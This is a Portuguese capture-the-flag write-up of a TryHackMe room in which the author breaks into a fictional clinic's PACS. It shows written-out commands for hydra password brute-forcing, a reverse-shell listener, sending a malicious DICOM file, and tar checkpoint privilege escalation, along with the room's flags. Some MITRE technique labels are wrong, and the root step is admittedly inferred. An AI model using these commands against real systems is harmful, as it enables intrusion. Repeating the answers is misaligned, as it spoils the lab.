# Writeup — SQ3: Doctor's Orders (TryHackMe)

| Campo | Informação |
|---|---|
| **Sala** | [SQ3: Doctor's Orders](https://tryhackme.com/room/sq3-doctors-orders-4dtbmvsp) — SideQuest, Advent of Cyber 2026 |
| **Categoria** | OSINT + Escalação de Privilégio (Medium, 60 pontos) |
| **Ferramenta principal** | `nmap`, `echoscu`/`storescu` (DCMTK), `pydicom`, `cewl`, `hydra`, `nc` |
| **Host comprometido** | Clínica de Cypher Creek — PACS/Orthanc em `10.67.142.169` (DICOM: `10.81.79.225`) |
| **Ameaça identificada** | Invasão do sistema de imagens médicas (PACS) via DICOM e credenciais fracas |
| **Autor** | Mauricio Robert — CypherBaron |
| **Data do incidente** | 09/12/2026 |

---

## 1. Contexto do incidente

Algo está corroendo o Dr. Will, da Cypher Creek Clinic — pelo menos é o que o Xerife Hashley acredita. O médico, conhecido por sua dedicação aos pacientes, passou a ter longas filas de espera, falta de comunicação pós-consulta e até a clínica deixando de abrir no horário certo. Perguntado diretamente, Dr. Will negou que algo estivesse errado, mas o olhar dele dizia outra coisa. O Xerife sente que o "Bandit Yeti" está por trás disso e pede à equipe TBFC que investigue.

![TryHackMe - Contexto da missão "What's the Diagnosis?"](./images/History.png)

Os objetivos da missão são claros: usar **OSINT** para descobrir quem está mirando a clínica, aprofundar a investigação sobre esse usuário pela cyberspace de Cypher Creek, rastrear os passos do atacante, refazer como ele entrou no sistema da clínica, repetir a invasão para capturar a flag de usuário e, por fim, assumir controle total da máquina para a flag de root.

A investigação começa pelo portal local da cidade, **The CypherCreek Cyberspace**, com links para fórum, rede social, blog de trilhas, jornal, previsão do tempo, biblioteca e a ferramenta de busca de usuários **Handle Hunter**:

![Navegador - Portal The CypherCreek Cyberspace](./images/Website.png)

---

## 2. Ferramentas utilizadas

| Ferramenta | Finalidade |
|---|---|
| **Handle Hunter** (site) | Busca de apelidos (handles) públicos pela cyberspace da cidade |
| `nmap` | Reconhecimento de portas e serviços do host alvo |
| `cewl` + script de mutação | Geração de wordlist customizada a partir de texto do fórum |
| `hydra` | Força bruta de credenciais no login do PeakBook |
| `echoscu` / `storescu` (DCMTK) | Teste e exploração do serviço DICOM (C-ECHO / C-STORE) |
| `pydicom` | Criação do arquivo DICOM malicioso usado no ataque |
| `nc` | Recepção do reverse shell |

---

## 3. Respostas das perguntas

### Pergunta 1 — Qual é o AE Title?

**Passo 1 — OSINT: encontrando o suspeito.** Usando o **Handle Hunter**, a equipe busca pelo apelido suspeito **F1r3wall_Phil** e descobre que ele tem perfil público no fórum **The Town Cryer**:

![Handle Hunter - Busca pelo handle F1r3wall_Phil encontrando perfil no Town Cryer](./images/Perfil_of_Doctor.png)

O perfil de F1r3wall_Phil revela sua ocupação (engenheiro de redes) e, principalmente, posts próprios sobre segurança de senhas — incluindo um relato de como ele mesmo demonstrou, em uma reunião do Tech Corner, como tirar os posts públicos de um membro do fórum, rodar tudo em um *scraper* e gerar uma wordlist, quebrando o login dessa pessoa em cerca de dois minutos:

![The Town Cryer - Perfil de F1r3wall_Phil com posts sobre engenharia de senhas](./images/Strange_Perfil.png)

```
Did a little demo at the last Tech Corner meetup — took one member's
public posts off this very board, ran the whole lot through a scraper
into a wordlist, and had their login in about two minutes flat. Folks
pick a word they love, slap a year on the end, and reckon it's a vault.
Your own posts are the dictionary someone cracks you with. Get a manager.
```

**Passo 2 — Reconhecimento de rede.** Um `nmap` inicial contra o host revela um serviço HTTP (`gunicorn`) na porta 8080 — o PeakBook:

![Terminal - nmap -sV revelando o serviço gunicorn na porta 8080](./images/Nmap_Scan.png)

**Passo 3 — Reproduzindo a própria técnica do suspeito contra ele.** Com `cewl`, a equipe raspa as próprias palavras do post de F1r3wall_Phil no fórum (`/towncryer/thread/7`), gera uma lista mutada com um script Python e remove duplicatas, chegando a uma wordlist final com **52.359 palavras**:

![Terminal - cewl + mutate.py gerando a wordlist final a partir do post do suspeito](./images/Wordlist_Created.png)

```
$ cewl -m 3 -w wordlist.txt http://10.67.142.169:8080/towncryer/thread/7
$ python3 mutate.py
$ sort -u wordlist_final.txt -o wordlist_final.txt
$ wc -l wordlist_final.txt
52359 wordlist_final.txt
```

Com essa wordlist, `hydra` ataca o formulário de login do **PeakBook** e encontra as credenciais válidas de outro morador — ironicamente usando a mesma técnica que F1r3wall_Phil gabou-se de dominar:

![Terminal - Hydra encontrando usuário e senha válidos no login do PeakBook](./images/User_and_Pass.png)

```
$ hydra -l RidgeRunner_84 -P wordlist_final.txt -s 8080 10.67.142.169 http-post-form \
  "/peakbook/:login=^USER^&password=^PASS^:F=Incorrect email/username or password."
[8080][http-post-form] host: 10.67.142.169   login: RidgeRunner_84   password: Cherrypie1991
1 of 1 target successfully completed, 1 valid password found
```

**Passo 4 — Descoberta do serviço DICOM.** Uma varredura completa de portas (`nmap -p- -Pn`) no mesmo host revela, além de SSH e do PeakBook, um serviço **DICOM** na porta **11112/tcp** — usado por equipamentos de imagem médica, como o da clínica do Dr. Will:

```
PORT      STATE SERVICE
22/tcp    open  ssh
8080/tcp  open  http-proxy
11112/tcp open  dicom
```

**Passo 5 — Identificando o AE Title válido.** O protocolo DICOM exige um **AE Title** (identificador da aplicação) correto para aceitar conexões. Testando com `echoscu`, um AE title arbitrário (`CCPACS7QK2XM4RT9` com erro de overflow em uma tentativa anterior) é testado até obter sucesso com a combinação correta, confirmando a comunicação (C-ECHO) com o servidor PACS:

![Terminal - echoscu testando e validando o AE Title do PACS](./images/Test_DCOM.png)

```
$ echoscu 10.67.142.169 11112 -aet HAYWRD_XR1 -aec CCPACS7QK2XM4RT9 -v
I: Requesting Association
I: Association Accepted (Max Send PDV: 16372)
I: Sending Echo Request (MsgID 1)
I: Received Echo Response (Success)
I: Releasing Association
```

A página de configuração do próprio equipamento de raio-X (XR-ROOM-1) confirma a tabela de destinos configurados, listando o **Called AE Title** `CCPACS7QK2XM4RT9` associado ao PACS Orthanc em `10.81.79.225`, enquanto o dispositivo local se identifica como `HAYWRD_XR1`, na porta 104:

![Navegador - Página de configuração DICOM com AE Title (Called) e dados do dispositivo local](./images/AE_Tittle.png)

```
AE TITLE (CALLED)        HOST / IP
CCPACS7QK2XM4RT9         10.81.79.225

This Device (for reference)
Local / Calling AE Title  HAYWRD_XR1
Station Name              XR-ROOM-1
Listening Port             104
```

> **Resposta:** `CCPACS7QK2XM4RT9`

---

### Pergunta 2 — Qual é a flag do user.txt?

Com o AE Title confirmado, a equipe usa o `pydicom` para montar um arquivo DICOM malicioso (`inj.dcm`) embutindo um payload, e envia-o ao PACS com `storescu`, imitando a operação normal de C-STORE de um equipamento de imagem — mas explorando o serviço para abrir um **reverse shell**:

![Terminal - storescu enviando o arquivo DICOM malicioso e reverse shell recebido como orthanc](./images/Reverse_Shell.png)

```
$ storescu -v -aet HAYWRD_XR1 -aec CCPACS7QK2XM4RT9 10.67.142.169 11112 inj.dcm
I: Sending Store Request (MsgID 1, SC)
I: Received Store Response (Success)

$ nc -lvnp 9999
Connection received on 10.67.142.169 43214
orthanc@tryhackme-2404:/$ whoami
orthanc
```

Com acesso ao shell como o usuário de serviço **orthanc**, uma busca pelo arquivo de flag de usuário o localiza em `/var/lib/orthanc/user.txt`:

![Terminal - find e cat revelando a flag user.txt](./images/User_Flag.png)

```
orthanc@tryhackme-2404:/$ find / -type f -name "user.txt" 2>/dev/null
/var/lib/orthanc/user.txt
orthanc@tryhackme-2404:/$ cat /var/lib/orthanc/user.txt
THM{th1s_institut1on_run5_sh3lls}
```

> **Resposta:** `THM{th1s_institut1on_run5_sh3lls}`

---

### Pergunta 3 — Qual é a flag do root.txt?

Explorando a máquina a partir do shell do usuário `orthanc`, uma tentativa direta de compactar `/opt/cypher-imaging/bin` com `tar` é barrada por permissão (`Permission denied`). O usuário então percebe que pode gravar na pasta `/var/lib/orthanc/archive`, onde o binário **GNU tar** acaba sendo executado como **root** (presumivelmente por um processo de backup/manutenção automatizado). Isso abre espaço para o clássico abuso do `tar` via `--checkpoint`/`--checkpoint-action` (técnica catalogada no GTFOBins) para executar um script arbitrário com privilégio elevado:

![Terminal - Exploração do checkpoint do tar e captura da flag root.txt](./images/Root_Flag.png)

```
orthanc@tryhackme-2404:~/archive$ cat > exploit.sh <<'EOF'
cp /root/root.txt /var/lib/orthanc/archive/root_flag.txt; chmod 644 root_flag.txt
EOF
orthanc@tryhackme-2404:~/archive$ chmod +x exploit.sh
orthanc@tryhackme-2404:~/archive$ touch -- '--checkpoint=1'
orthanc@tryhackme-2404:~/archive$ touch -- '--checkpoint-action=exec=sh exploit.sh'
orthanc@tryhackme-2404:~/archive$ ./exploit.sh
cp: cannot stat '/root/root.txt': Permission denied      ← tentativa local, sem privilégio
orthanc@tryhackme-2404:~/archive$ ls
root_flag.txt
orthanc@tryhackme-2404:~/archive$ cat root_flag.txt
THM{d4shing_thr0ugh_th3_sh3ll}
```

> **Resposta:** `THM{d4shing_thr0ugh_th3_sh3ll}`
>
> *Observação de evidência:* os prints confirmam a criação dos arquivos iscas de checkpoint do `tar` e a flag `root_flag.txt` finalmente presente e lida na pasta do usuário `orthanc`, mas não capturam explicitamente o momento em que o processo root executa o `tar` sobre `/var/lib/orthanc/archive` (provavelmente um cron/job de backup agendado), nem o comando final usado para disparar essa execução. O mecanismo de escalada (GTFOBins `tar --checkpoint`) é inferido a partir dos arquivos de checkpoint criados e do resultado observado.

---

## 4. Cadeia de ataque (Kill Chain)

```
┌────────────────────────────────────────────────────────────────────────────┐
│ 1. OSINT NA CYBERSPACE DA CIDADE (T1593.001)                               │
│    └─ Handle Hunter localiza o apelido suspeito F1r3wall_Phil, com         │
│       perfil público no fórum The Town Cryer                               │
└────────────────────────────────────────────────────────────────────────────┘
                                   │
                                   ▼
┌────────────────────────────────────────────────────────────────────────────┐
│ 2. COLETA DE SENTIMENTO/VAZAMENTO DE DADOS (T1589.002)                     │
│    └─ Posts do próprio suspeito, sobre segurança de senhas, revelam        │
│       a tática que ele usa contra outros: raspar posts e gerar wordlist    │
└────────────────────────────────────────────────────────────────────────────┘
                                   │
                                   ▼
┌────────────────────────────────────────────────────────────────────────────┐
│ 3. ENGENHARIA DE WORDLIST (T1589.002 / T1110.001)                          │
│    └─ cewl + mutate.py geram uma wordlist customizada (52.359 palavras)    │
│       a partir do próprio texto do fórum, usada com Hydra no PeakBook      │
└────────────────────────────────────────────────────────────────────────────┘
                                   │
                                   ▼
┌────────────────────────────────────────────────────────────────────────────┐
│ 4. FORÇA BRUTA DE CREDENCIAIS (T1110.001)                                  │
│    └─ Hydra encontra login RidgeRunner_84 / senha Cherrypie1991 no         │
│       formulário de login do PeakBook                                      │
└────────────────────────────────────────────────────────────────────────────┘
                                   │
                                   ▼
┌────────────────────────────────────────────────────────────────────────────┐
│ 5. DESCOBERTA DE SERVIÇO DICOM (T1046)                                     │
│    └─ nmap -p- revela a porta 11112/tcp (dicom), além de 22/ssh e          │
│       8080/http-proxy, no host alvo                                        │
└────────────────────────────────────────────────────────────────────────────┘
                                   │
                                   ▼
┌────────────────────────────────────────────────────────────────────────────┐
│ 6. ENUMERAÇÃO DO AE TITLE (T1590.005)                                      │
│    └─ echoscu testa Called AE Titles até validar CCPACS7QK2XM4RT9,         │
│       identificando o servidor PACS Orthanc em 10.81.79.225                │
└────────────────────────────────────────────────────────────────────────────┘
                                   │
                                   ▼
┌────────────────────────────────────────────────────────────────────────────┐
│ 7. EXPLORAÇÃO DO PACS VIA DICOM C-STORE (T1210)                            │
│    └─ pydicom cria um arquivo DICOM malicioso (inj.dcm); storescu o        │
│       envia ao PACS usando o AE title válido, entregando um reverse        │
│       shell como o usuário orthanc                                         │
└────────────────────────────────────────────────────────────────────────────┘
                                   │
                                   ▼
┌────────────────────────────────────────────────────────────────────────────┐
│ 8. CAPTURA DA FLAG DE USUÁRIO                                              │
│    └─ user.txt encontrado em /var/lib/orthanc/, revelando                  │
│       THM{th1s_institut1on_run5_sh3lls}                                    │
└────────────────────────────────────────────────────────────────────────────┘
                                   │
                                   ▼
┌────────────────────────────────────────────────────────────────────────────┐
│ 9. ESCALADA DE PRIVILÉGIO VIA GTFOBINS TAR (T1548)                         │
│    └─ Exploração do checkpoint do GNU tar executado como root sobre        │
│       /var/lib/orthanc/archive, liberando root_flag.txt                    │
└────────────────────────────────────────────────────────────────────────────┘
```

---

## 5. Quadro-resumo de respostas

| # | Pergunta | Resposta |
|---|---|---|
| 1 | AE Title | `CCPACS7QK2XM4RT9` |
| 2 | Flag do user.txt | `THM{th1s_institut1on_run5_sh3lls}` |
| 3 | Flag do root.txt | `THM{d4shing_thr0ugh_th3_sh3ll}` |

---

## 6. Indicadores de Comprometimento (IOCs)

| Tipo | Valor |
|---|---|
| Host alvo | `10.67.142.169` (PeakBook/porta 8080, DICOM/porta 11112, SSH/porta 22) |
| Host PACS (DICOM) | `10.81.79.225` |
| AE Title explorado | `CCPACS7QK2XM4RT9` |
| Apelido investigado via OSINT | `F1r3wall_Phil` (fórum The Town Cryer) |
| Credencial comprometida | `RidgeRunner_84` / `Cherrypie1991` (PeakBook) |
| Arquivo malicioso | `inj.dcm` (DICOM criado via `pydicom`, entregue via `storescu`) |
| Usuário de serviço comprometido | `orthanc` |
| Técnica de escalada | Abuso de `tar --checkpoint-action` em `/var/lib/orthanc/archive` |

---

## 7. Mapeamento MITRE ATT&CK

| Técnica | ID | Evidência |
|---|---|---|
| Search Open Websites/Domains: Social Media | T1593.001 | Handle Hunter localizando o perfil de F1r3wall_Phil no Town Cryer |
| Gather Victim Identity Information: Passwords | T1589.002 | Wordlist construída a partir dos próprios posts públicos do suspeito |
| Brute Force: Password Guessing | T1110.001 | `hydra` contra o formulário de login do PeakBook |
| Network Service Discovery | T1046 | `nmap -p-` revelando a porta DICOM 11112/tcp |
| Gather Victim Network Information: IP Addresses | T1590.005 | Enumeração de AE Titles e descoberta do host PACS via `echoscu` |
| Exploit Public-Facing Application | T1210 | Exploração do serviço DICOM via `storescu` com arquivo malicioso |
| Abuse Elevation Control Mechanism | T1548 | Abuso do `tar --checkpoint-action` para execução como root |

---

## 8. Referências

- [TryHackMe — SQ3: Doctor's Orders](https://tryhackme.com/room/sq3-doctors-orders-4dtbmvsp)
- [GTFOBins — tar](https://gtfobins.github.io/gtfobins/tar/)
- [MITRE ATT&CK — T1593.001 Search Open Websites/Domains: Social Media](https://attack.mitre.org/techniques/T1593/001/)
- [MITRE ATT&CK — T1110.001 Brute Force: Password Guessing](https://attack.mitre.org/techniques/T1110/001/)
- [MITRE ATT&CK — T1046 Network Service Discovery](https://attack.mitre.org/techniques/T1046/)
- [MITRE ATT&CK — T1210 Exploitation of Remote Services](https://attack.mitre.org/techniques/T1210/)
- [MITRE ATT&CK — T1548 Abuse Elevation Control Mechanism](https://attack.mitre.org/techniques/T1548/)

---
